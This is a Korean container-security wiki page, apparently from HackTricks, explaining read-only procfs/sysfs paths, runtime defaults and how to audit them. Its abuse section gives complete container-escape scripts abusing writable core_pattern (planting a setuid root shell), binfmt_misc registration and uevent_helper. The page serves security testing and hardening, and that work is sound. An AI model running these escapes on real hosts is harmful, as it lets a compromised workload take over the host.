# <span class="translation-source-anchor" id="read-only-system-paths"></span>읽기 전용 시스템 경로

{{#include ../../../../banners/hacktricks-training.md}}

읽기 전용 시스템 경로는 마스킹된 경로와는 별개의 보호 기능입니다. 경로를 완전히 숨기는 대신 런타임에서 경로를 노출하되 읽기 전용으로 마운트합니다. 읽기 접근은 허용해도 되거나 운영상 필요한 반면 쓰기는 너무 위험할 수 있는 일부 procfs 및 sysfs 위치에 흔히 적용됩니다.

목적은 간단합니다. 많은 커널 인터페이스는 쓰기가 가능해지면 훨씬 더 위험해집니다. 읽기 전용 마운트가 모든 정찰 가치를 없애지는 않지만, 침해된 워크로드가 해당 경로를 통해 커널에 직접 연결된 파일을 수정하지 못하게 합니다.

## <span class="translation-source-anchor" id="operation"></span>작동 방식

런타임은 proc/sys 뷰의 일부를 읽기 전용으로 설정하는 경우가 많습니다. 런타임과 호스트에 따라 다음과 같은 경로가 포함될 수 있습니다.

- `/proc/sys`
- `/proc/sysrq-trigger`
- `/proc/irq`
- `/proc/bus`

실제 목록은 다르지만 원칙은 같습니다. 필요한 곳에서는 볼 수 있도록 허용하고, 기본적으로 변경은 거부합니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab"></span>실습

Docker에 선언된 읽기 전용 경로 목록을 확인합니다.

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'
```

컨테이너 내부에서 마운트된 proc/sys 뷰를 확인합니다.

```bash
mount | grep -E '/proc|/sys'
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head
find /sys -maxdepth 3 -writable 2>/dev/null | head
```

## <span class="translation-source-anchor" id="security-impact"></span>보안 영향

읽기 전용 시스템 경로는 호스트에 영향을 미치는 여러 유형의 악용 가능성을 줄입니다. 공격자가 procfs 또는 sysfs를 살펴볼 수 있더라도, 해당 경로에 쓸 수 없다면 커널 튜너블, 크래시 핸들러, 모듈 로딩 도우미 또는 기타 제어 인터페이스와 관련된 직접적인 수정 경로가 상당수 차단됩니다. 노출 자체가 사라지는 것은 아니지만, 정보 유출에서 호스트에 영향을 미치는 단계로 넘어가기가 더 어려워집니다.

## <span class="translation-source-anchor" id="misconfigurations"></span>잘못된 구성

주요 실수로는 민감한 경로의 마스킹을 해제하거나 읽기-쓰기로 다시 마운트하는 것, 쓰기 가능한 바인드 마운트로 호스트의 proc/sys 콘텐츠를 직접 노출하는 것, 더 안전한 런타임 기본값을 사실상 우회하는 권한 모드를 사용하는 것이 있습니다. Kubernetes에서 `procMount: Unmasked`와 권한이 높은 워크로드는 proc 보호가 약해지는 상황과 함께 나타나는 경우가 많습니다.<sup>[[2]](#references)</sup> 또 흔히 저지르는 운영상 실수는 런타임이 보통 이러한 경로를 읽기 전용으로 마운트하므로 모든 워크로드가 여전히 그 기본 설정을 상속한다고 가정하는 것입니다.

## <span class="translation-source-anchor" id="abuse"></span>악용

보호가 미흡하다면 먼저 쓰기 가능한 proc/sys 항목을 찾아보세요.

```bash
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50   # Find writable kernel tunables reachable from the container
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50        # Find writable sysfs entries that may affect host devices or kernel state
```

쓰기 가능한 항목이 있다면 다음과 같은 경로를 우선 살펴보세요.

```bash
cat /proc/sys/kernel/core_pattern 2>/dev/null        # Crash handler path; writable access can lead to host code execution after a crash
cat /proc/sys/kernel/modprobe 2>/dev/null            # Kernel module helper path; useful to evaluate helper-path abuse opportunities
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null      # Whether binfmt_misc is active; writable registration may allow interpreter-based code execution
cat /proc/sys/vm/panic_on_oom 2>/dev/null            # Global OOM handling; useful for evaluating host-wide denial-of-service conditions
cat /sys/kernel/uevent_helper 2>/dev/null            # Helper executed for kernel uevents; writable access can become host code execution
```

다음 명령으로 확인할 수 있는 정보:

- `/proc/sys` 아래에 쓰기 가능한 항목이 있다는 것은 컨테이너가 단순히 호스트 커널 동작을 살펴보는 데 그치지 않고 이를 변경할 수도 있다는 뜻인 경우가 많습니다.
- `core_pattern`은 특히 중요합니다. 호스트에 영향을 미치는 이 값을 쓸 수 있다면 파이프 핸들러를 설정한 뒤 프로세스를 충돌시켜 호스트 코드 실행 경로로 악용할 수 있습니다.
- `modprobe`는 모듈 로딩 관련 작업에서 커널이 사용하는 도우미를 나타냅니다. 쓰기 가능한 경우 전형적인 고가치 공격 대상입니다.
- `binfmt_misc`는 사용자 지정 인터프리터 등록이 가능한지 알려 줍니다. 등록 경로에 쓰기 권한이 있다면, 단순한 정보 유출을 넘어 코드 실행 수단으로 악용될 수 있습니다.
- `panic_on_oom`은 호스트 전체에 영향을 미치는 커널 결정을 제어하므로, 리소스 고갈을 호스트 서비스 거부로 이어지게 할 수 있습니다.
- `uevent_helper`는 쓰기 가능한 sysfs 헬퍼 경로를 통해 호스트 컨텍스트에서 코드가 실행될 수 있음을 보여 주는 가장 명확한 사례 중 하나입니다.

주목할 만한 발견으로는 일반적으로 읽기 전용이어야 하는, 호스트에 영향을 미치는 proc 설정이나 sysfs 항목에 쓰기 권한이 있는 경우가 있습니다. 이 시점에서 워크로드는 제한된 컨테이너 환경을 벗어나 커널에 실질적인 영향을 미칠 수 있는 상태에 이른 것입니다.

### <span class="translation-source-anchor" id="full-example-core_pattern-host-escape"></span>전체 예시: `core_pattern`을 이용한 호스트 탈출

컨테이너 내부에서 `/proc/sys/kernel/core_pattern`에 쓰기 권한이 있고 해당 경로가 호스트 커널 뷰를 가리킨다면, 크래시 이후 페이로드를 실행하도록 악용할 수 있습니다:

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

해당 경로가 실제로 호스트 커널에 연결되어 있다면 페이로드가 호스트에서 실행되고 setuid 셸을 남깁니다.

### <span class="translation-source-anchor" id="full-example-binfmt_misc-registration"></span>전체 예시: `binfmt_misc` 등록

`/proc/sys/fs/binfmt_misc/register`에 쓰기 권한이 있다면 사용자 지정 인터프리터를 등록하여 해당 파일이 실행될 때 코드를 실행할 수 있습니다:

```bash
mount | grep binfmt_misc || mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc
cat <<'EOF' > /tmp/h
#!/bin/sh
id > /tmp/binfmt.out
EOF
chmod +x /tmp/h
printf ':hack:M::HT::/tmp/h:\n' > /proc/sys/fs/binfmt_misc/register
printf 'HT' > /tmp/test.ht
chmod +x /tmp/test.ht
/tmp/test.ht
cat /tmp/binfmt.out
```

호스트에 영향을 미치면서 쓰기 가능한 `binfmt_misc`에서는 커널이 트리거하는 인터프리터 경로에서 코드가 실행됩니다.

### <span class="translation-source-anchor" id="full-example-uevent_helper"></span>전체 예시: `uevent_helper`

`/sys/kernel/uevent_helper`에 쓰기 권한이 있다면 일치하는 이벤트가 트리거될 때 커널이 호스트 경로의 헬퍼를 호출할 수 있습니다:

```bash
cat <<'EOF' > /tmp/evil-helper
#!/bin/sh
id > /tmp/uevent.out
EOF
chmod +x /tmp/evil-helper
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
echo "$overlay/tmp/evil-helper" > /sys/kernel/uevent_helper
echo change > /sys/class/mem/null/uevent
cat /tmp/uevent.out
```

이것이 매우 위험한 이유는 안전하게 컨테이너만을 대상으로 하는 환경이 아니라 호스트 파일 시스템 관점에서 헬퍼 경로가 확인되기 때문입니다.

## <span class="translation-source-anchor" id="checks"></span>점검

이러한 검사를 통해 procfs/sysfs가 예상대로 읽기 전용으로 노출되는지, 그리고 워크로드가 여전히 민감한 커널 인터페이스를 수정할 수 있는지 확인합니다.

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'   # Runtime-declared read-only paths
mount | grep -E '/proc|/sys'                                      # Actual mount options
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head           # Writable procfs tunables
find /sys -maxdepth 3 -writable 2>/dev/null | head                # Writable sysfs paths
```

여기서 주목할 점:

- 일반적인 보안 강화 워크로드에서는 쓰기 가능한 proc/sys 항목이 거의 없어야 합니다.
- 쓰기 가능한 `/proc/sys` 경로는 일반적인 읽기 권한보다 더 중요할 때가 많습니다.
- 런타임에서는 경로가 읽기 전용이라고 표시되지만 실제로는 쓰기가 가능하다면 마운트 전파, 바인드 마운트, 권한 설정을 꼼꼼히 검토하세요.

## <span class="translation-source-anchor" id="runtime-defaults"></span>런타임 기본값

| 런타임 / 플랫폼 | 기본 상태 | 기본 동작 | 흔히 수동으로 약화하는 방법 |
| --- | --- | --- | --- |
| Docker Engine | 기본적으로 활성화됨 | Docker는 민감한 proc 항목에 대한 기본 읽기 전용 경로 목록을 정의합니다 | 호스트의 proc/sys 마운트를 노출하거나 `--privileged`를 사용합니다. |
| Podman | 기본적으로 활성화됨 | Podman은 명시적으로 완화하지 않는 한 기본 읽기 전용 경로를 적용합니다 | `--security-opt unmask=ALL`, 광범위한 호스트 마운트, `--privileged` |
| Kubernetes | 런타임 기본값을 상속함 | Pod 설정이나 호스트 마운트로 약화되지 않는 한 기본 런타임의 읽기 전용 경로 모델을 사용합니다 | `procMount: Unmasked`, 권한이 높은 워크로드, 쓰기 가능한 호스트 proc/sys 마운트 |
| Kubernetes에서의 containerd / CRI-O | 런타임 기본값 | 일반적으로 OCI/런타임 기본값을 따릅니다 | Kubernetes 행과 동일합니다. 런타임 설정을 직접 변경하면 동작이 약화될 수 있습니다 |

핵심은 읽기 전용 시스템 경로가 일반적으로 런타임 기본값으로 설정되지만, 권한이 높은 모드나 호스트 바인드 마운트로 쉽게 무력화될 수 있다는 점입니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [OCI 런타임 사양: Linux 컨테이너 구성(maskedPaths / readonlyPaths)](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md)
- [2] [Kubernetes API 참조: Pod v1 (SecurityContext.procMount)](https://kubernetes.io/docs/reference/kubernetes-api/workload-resources/pod-v1/)

{{#include ../../../../banners/hacktricks-training.md}}
